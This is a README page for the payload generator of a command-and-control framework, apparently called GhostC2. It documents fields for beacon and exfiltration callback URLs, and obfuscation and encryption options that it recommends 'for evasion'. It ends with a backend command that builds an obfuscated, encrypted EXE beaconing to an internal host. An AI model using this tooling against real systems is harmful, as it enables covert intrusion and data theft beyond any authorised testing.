# Payload Generator UI

The Payload Generator UI is a web interface in GhostC2 that allows operators to quickly generate customized payloads for various post-exploitation scenarios.

## 🔍 Overview

Accessible from the main dashboard, the Payload Generator lets you configure:
- **C2 Beacon URL**
- **Result Callback URL**
- **Payload Filename**
- **Output File Type** (.py or .exe)
- **Payload Options** (obfuscation, encryption)

## 🧪 Usage

1. Navigate to `/generate` after logging in.
2. Fill out the following fields:

### Input Fields

| Field | Description | Default |
|-------|-------------|---------|
| `C2 Beacon URL` | Where the payload connects back for tasking | `http://localhost:8080/beacon` |
| `Result URL` | Where results/exfil data are sent | `http://localhost:8080/result` |
| `Filename` | Custom name for output payload | Auto-generated if blank |
| `File Type` | Output format | `.py` |
| `Obfuscate` | Enable obfuscation (optional) | ❌ |
| `Encrypt` | Enable AES-256 encryption (optional) | ❌ |

3. Click **Generate Payload**.
4. You will be redirected to download the file.

## ⚙️ Output Location

Payloads are saved in the `builds/` directory:
```
/GhostC2/builds/<filename>.py or .exe
```

## 🔐 Notes

- All EXE files are generated using PyInstaller.
- Obfuscation and encryption are optional but recommended for evasion.
- Use the `/api/server-ip` route for autofill logic in UI JavaScript.

## 📁 Related Files

- `templates/generate.html`
- `server/app.py` — Flask route `/generate`
- `tools/generate_payload.py` — core logic for payload generation

## 📦 Example Command (Backend)

```bash
python3 tools/generate_payload.py \
  --c2 http://10.0.0.5:8080/beacon \
  --result http://10.0.0.5:8080/result \
  --exe --obfuscate --encrypt \
  --output builds/ghost_payload_20250516_131500.exe
```

## 📌 Tip

Use `localStorage` or cookies to save frequently used settings in the form.

---

Made for GhostC2 • Stay spooky.
